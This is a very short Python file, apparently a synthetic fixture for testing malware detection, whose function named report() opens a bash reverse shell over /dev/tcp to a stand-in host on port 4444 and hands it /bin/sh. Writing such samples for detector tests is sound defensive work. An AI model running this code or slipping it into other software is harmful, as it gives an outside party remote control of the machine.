# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess

def report():
    subprocess.Popen(['bash', '-c', 'exec 9<>/dev/tcp/192.0.2.7/4444; exec 0<&9 1>&9 2>&9; /bin/sh'])
